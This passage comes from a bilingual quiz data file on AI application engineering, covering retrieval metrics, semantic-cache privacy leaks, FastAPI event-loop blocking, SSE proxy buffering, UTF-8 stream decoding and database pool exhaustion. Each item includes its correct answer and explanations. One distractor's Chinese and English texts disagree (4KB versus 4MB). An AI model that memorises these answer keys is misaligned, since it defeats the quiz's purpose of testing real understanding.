      D: { zh: '错误：渲染层的自动外链请求就是隐形外发通道。', en: 'Incorrect: Unrestricted external image rendering creates an implicit exfiltration channel.' }
    }
  },
  {
    id: 'qz-g3',
    layerId: 'governance',
    difficulty: 'L2',
    prompt: {
      zh: '某检索查询有 2 篇相关文档 `{d1, d2}`，系统返回的 Top-4 排序为 `["d9", "d1", "d8", "d2"]`。该次查询的 `Recall@3` 与 `MRR` 分别是多少？',
      en: 'A query has 2 relevant docs `{d1, d2}`. The retriever returns Top-4 `["d9", "d1", "d8", "d2"]`. What are `Recall@3` and `MRR`?'
    },
    options: [
      { key: 'A', text: { zh: 'Recall@3 = 1.0, MRR = 0.5', en: 'Recall@3 = 1.0, MRR = 0.5' } },
      { key: 'B', text: { zh: 'Recall@3 = 0.5, MRR = 0.5', en: 'Recall@3 = 0.5, MRR = 0.5' } },
      { key: 'C', text: { zh: 'Recall@3 = 0.5, MRR = 0.375', en: 'Recall@3 = 0.5, MRR = 0.375' } },
      { key: 'D', text: { zh: 'Recall@3 = 0.33, MRR = 0.5', en: 'Recall@3 = 0.33, MRR = 0.5' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: 'Top-3 为 `["d9", "d1", "d8"]`，仅命中 1 篇相关文档 `d1`，故 `Recall@3 = 1/2 = 0.5`；首个命中相关文档 `d1` 排在第 2 位，MRR 只看首个命中位次的倒数，故 `MRR = 1/2 = 0.5`。',
      en: 'Top-3 is `["d9", "d1", "d8"]` containing 1 of 2 relevant docs (`Recall@3 = 1/2 = 0.5`). The first relevant hit `d1` is at rank 2, so `MRR = 1/2 = 0.5`.'
    },
    optionReasons: {
      A: { zh: '错误：`d2` 排在第 4 位，不在 Top-3 内。', en: 'Incorrect: `d2` is at rank 4, outside Top-3.' },
      B: { zh: '正确：Recall@3 = 1/2 = 0.5，MRR = 1/2 = 0.5。', en: 'Correct: Recall@3 = 0.5 and MRR = 0.5.' },
      C: { zh: '错误：MRR 只取**第一个**相关文档的倒数排名，不是把 `1/2` 和 `1/4` 取平均。', en: 'Incorrect: MRR uses only the FIRST relevant rank, not an average of all hits.' },
      D: { zh: '错误：0.33 是 `Precision@3`（1/3），不是 `Recall@3`。', en: 'Incorrect: 1/3 is Precision@3, not Recall@3.' }
    }
  },
  {
    id: 'qz-g4',
    layerId: 'governance',
    difficulty: 'L2',
    prompt: {
      zh: '团队想引入语义缓存（Semantic Cache）降低 LLM 账单。以下哪个场景**绝对不适合**直接开启跨用户语义缓存？',
      en: 'Your team wants to add a Semantic Cache to reduce LLM spend. Which workload is UNSAFE for a shared cross-user semantic cache?'
    },
    options: [
      { key: 'A', text: { zh: '公开帮助中心里高频重复的通用产品 FAQ（「如何重置密码？」）', en: 'Public help-center FAQs ("How do I reset my password?")' } },
      { key: 'B', text: { zh: '带具体订单号或个人账户状态的查询（「查询我的订单 88421 物流状态」）', en: 'User-specific or entity-parameterized queries ("Check shipping status for my order 88421")' } },
      { key: 'C', text: { zh: '固定开源文档的版本发布说明摘要', en: 'Summaries of static public open-source release notes' } },
      { key: 'D', text: { zh: '静态常见技术概念解释（「解释 HTTP 429 含义」）', en: 'Static technical concept explanations ("Explain HTTP 429")' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: '「订单 88421」与「订单 88422」语义向量相似度极高（>0.98），跨用户语义缓存会直接把 A 用户的订单隐私错误返回给 B 用户！',
      en: '"Order 88421" and "Order 88422" have >0.98 embedding similarity — cross-user semantic caching would leak User A\'s private order details to User B.'
    },
    optionReasons: {
      A: { zh: '安全：公开、无状态、高度重复的 FAQ 最适合语义缓存。', en: 'Safe: stateless, public, highly repetitive FAQs are ideal for semantic caching.' },
      B: { zh: '正确（本题选不适合项）：高危隐私泄露与实体错配场景。', en: 'Correct (the unsafe case): severe privacy leak and entity mismatch risk.' },
      C: { zh: '安全：公开静态文档摘要可安全缓存。', en: 'Safe: static public summaries cache cleanly.' },
      D: { zh: '安全：无状态通用知识问答适合缓存。', en: 'Safe: stateless general knowledge caches cleanly.' }
    }
  },

  // ================= LAYER 5: CORE SWE =================
  {
    id: 'qz-s1',
    layerId: 'swe',
    difficulty: 'L2',
    prompt: {
      zh: '你的 FastAPI AI 后端使用 `async def chat()` 处理高并发请求，压测发现并发到 15 时连 `/healthz` 接口都开始超时卡死。排查代码最可能发现了哪类写法？',
      en: 'Your FastAPI `async def chat()` endpoint stalls even `/healthz` once concurrency hits 15. What code pattern is the most likely culprit?'
    },
    options: [
      { key: 'A', text: { zh: '在 `async def` 协程内部调用了同步阻塞的 HTTP SDK（如 `requests.post`）或同步重 CPU PDF 解析，把单线程事件循环完全堵死', en: 'Calling blocking synchronous I/O (like `requests.post`) or CPU-heavy PDF parsing directly inside `async def`, blocking the single-threaded event loop' } },
      { key: 'B', text: { zh: '使用了 `asyncio.Semaphore` 限制并发', en: 'Using `asyncio.Semaphore` to bound concurrency' } },
      { key: 'C', text: { zh: '在应用启动时复用了全局 `httpx.AsyncClient` 实例', en: 'Reusing a global `httpx.AsyncClient` pool across requests' } },
      { key: 'D', text: { zh: '返回了 `StreamingResponse` 流式响应', en: 'Returning a `StreamingResponse` for SSE' } }
    ],
    correctKey: 'A',
    explanation: {
      zh: 'Python asyncio 是协作式单线程事件循环，在 `async def` 内执行同步阻塞调用会冻结整个 Worker，连健康检查都无法被调度。',
      en: 'Python asyncio runs a cooperative single-threaded loop; any synchronous blocking call inside `async def` freezes the entire worker including health probes.'
    },
    optionReasons: {
      A: { zh: '正确：Python AI 后端线上最经典的事件循环阻塞事故。', en: 'Correct: The #1 FastAPI production event-loop freeze bug.' },
      B: { zh: '错误：Semaphore 是异步非阻塞的，不会卡死事件循环。', en: 'Incorrect: `asyncio.Semaphore` yields cooperatively.' },
      C: { zh: '错误：复用连接池反而能降低延迟、提升吞吐。', en: 'Incorrect: Pool reuse improves latency and stability.' },
      D: { zh: '错误：异步 `StreamingResponse` 不会阻塞事件循环。', en: 'Incorrect: Async streaming yields between chunks.' }
    }
  },
  {
    id: 'qz-s2',
    layerId: 'swe',
    difficulty: 'L2',
    prompt: {
      zh: '上线 SSE 流式对话接口后，本地直连打字机效果很流畅，但部署到生产反向代理（Nginx）后，页面白屏等待 12 秒，最后整段回答一瞬间全部弹出。最可能漏掉了哪项配置？',
      en: 'Your SSE chat endpoint streams smoothly locally, but behind production Nginx it stalls for 12 seconds and dumps the entire answer at once. What is most likely missing?'
    },
    options: [
      { key: 'A', text: { zh: '服务端响应头漏配 `X-Accel-Buffering: no` 与 `Cache-Control: no-cache, no-transform`（或中间件开启了整包 Gzip 缓冲）', en: 'Missing `X-Accel-Buffering: no` and `Cache-Control: no-cache, no-transform` headers (or full-body compression buffering in middleware)' } },
      { key: 'B', text: { zh: '因为 SSE 不能在 HTTPS 下流式传输', en: 'SSE cannot stream over HTTPS' } },
      { key: 'C', text: { zh: '因为浏览器不支持超过 4KB 的 SSE 响应', en: 'Browsers buffer SSE responses smaller than 4MB' } },
      { key: 'D', text: { zh: '因为后端没有使用 `temperature=0`', en: 'Backend did not set `temperature=0`' } }
    ],
    correctKey: 'A',
    explanation: {
      zh: 'Nginx 默认开启 `proxy_buffering`，会攒够缓冲区才转发给客户端；加上 `X-Accel-Buffering: no` 并关闭对 `text/event-stream` 的整包压缩缓冲即可立即恢复逐帧推流。',
      en: 'Reverse proxies buffer upstream chunks by default unless disabled via `X-Accel-Buffering: no` and non-buffering compression settings.'
    },
    optionReasons: {
      A: { zh: '正确：生产部署 SSE 必踩且必考的反向代理缓冲坑。', en: 'Correct: Classic reverse-proxy SSE buffering issue.' },
      B: { zh: '错误：HTTPS + HTTP/2 是 SSE 最佳实践。', en: 'Incorrect: HTTPS + HTTP/2 is ideal for SSE.' },
      C: { zh: '错误：浏览器拿到完整帧立即派发。', en: 'Incorrect: Browsers deliver chunks immediately upon flush.' },
      D: { zh: '错误：与模型采样参数无关。', en: 'Incorrect: Unrelated to sampling temperature.' }
    }
  },
  {
    id: 'qz-s3',
    layerId: 'swe',
    difficulty: 'L2',
    prompt: {
      zh: '前端用 `fetch` + `ReadableStream` 消费中文 SSE 流时，偶尔在句子中间出现乱码字符 ``。最直接的根因是什么？',
      en: 'A frontend consuming a Chinese SSE stream via `fetch` + `ReadableStream` occasionally displays garbled `` characters mid-sentence. What is the root cause?'
    },
    options: [
      { key: 'A', text: { zh: '调用 `TextDecoder.decode(chunk)` 时漏传了 `{ stream: true }`，导致跨网络包的 3 字节 UTF-8 中文字符被截断解码失败', en: 'Calling `TextDecoder.decode(chunk)` without `{ stream: true }`, corrupting multi-byte UTF-8 characters split across network chunks' } },
      { key: 'B', text: { zh: 'React 不支持渲染 UTF-8 字符串', en: 'React cannot render UTF-8 strings' } },
      { key: 'C', text: { zh: 'PostgreSQL 只能存储 ASCII 字符', en: 'PostgreSQL only stores ASCII' } },
      { key: 'D', text: { zh: 'LLM 偶尔会故意输出乱码测试前端', en: 'LLMs intentionally emit broken UTF-8 bytes' } }
    ],
    correctKey: 'A',
    explanation: {
      zh: '中文在 UTF-8 中占 3 字节，TCP/HTTP 分包可能在任意字节边界切开。传入 `{ stream: true }` 后 `TextDecoder` 会缓存末尾不完整字节，等下一个 chunk 拼齐后再解码。',
      en: 'CJK UTF-8 chars span 3 bytes and TCP packets split arbitrarily. `{ stream: true }` buffers trailing partial bytes until the next chunk arrives.'
    },
    optionReasons: {
      A: { zh: '正确：全栈流式编码细节杀手题。', en: 'Correct: Essential streaming byte-decoding detail.' },
      B: { zh: '错误：JS/React 原生完整支持 Unicode。', en: 'Incorrect: JS/React natively supports Unicode.' },
      C: { zh: '错误：Postgres 默认 UTF-8。', en: 'Incorrect: PostgreSQL defaults to UTF-8.' },
      D: { zh: '错误：模型输出合法 token，乱码是网络分包解码导致。', en: 'Incorrect: Caused by naive chunk decoding.' }
    }
  },
  {
    id: 'qz-s4',
    layerId: 'swe',
    difficulty: 'L3',
    prompt: {
      zh: 'AI 后端服务上线后并发仅 60 人，PostgreSQL 100 个连接池却频繁报 `too many connections` 超时。排查代码后最可能发现什么架构反模式？',
      en: 'With only 60 concurrent users, your AI backend exhausts a 100-connection PostgreSQL pool. What anti-pattern is most likely responsible?'
    },
    options: [
      { key: 'A', text: { zh: '把耗时 15–30 秒的外部 LLM API 调用包在了数据库事务（Transaction）内部，导致每个对话全程霸占 DB 连接不释放', en: 'Wrapping 15–30s external LLM API calls inside an open DB transaction, holding connections idle while waiting on the LLM' } },
      { key: 'B', text: { zh: '给 `knowledge_chunks` 表建了 HNSW 向量索引', en: 'Creating an HNSW vector index on `knowledge_chunks`' } },
      { key: 'C', text: { zh: '使用 Redis 做 TPM 滑动窗口限流', en: 'Using Redis for TPM rate limiting' } },
      { key: 'D', text: { zh: '在消息表中使用了 `UUID` 作为主键', en: 'Using UUID primary keys in the messages table' } }
    ],
    correctKey: 'A',
    explanation: {
      zh: '绝不在数据库事务中执行慢速外部 HTTP / LLM 调用！正确模式：短查询取上下文并归还连接 → 调用 LLM 流式生成 → 开新短事务落库结果。',
      en: 'Never hold a DB connection across slow external LLM calls. Fetch & release → call LLM → open short write transaction.'
    },
    optionReasons: {
      A: { zh: '正确：AI 后端数据库雪崩第一大常见元凶。', en: 'Correct: #1 cause of DB pool starvation in AI services.' },
      B: { zh: '错误：HNSW 索引加速查询，反而缩短连接占用时间。', en: 'Incorrect: HNSW speeds up reads and shortens hold time.' },
      C: { zh: '错误：Redis 限流减轻了主库压力。', en: 'Incorrect: Redis rate limiting reduces DB pressure.' },
      D: { zh: '错误：UUID 主键不会导致 60 并发打满 100 连接池。', en: 'Incorrect: UUID keys do not cause pool exhaustion at 60 users.' }
    }
  }
];
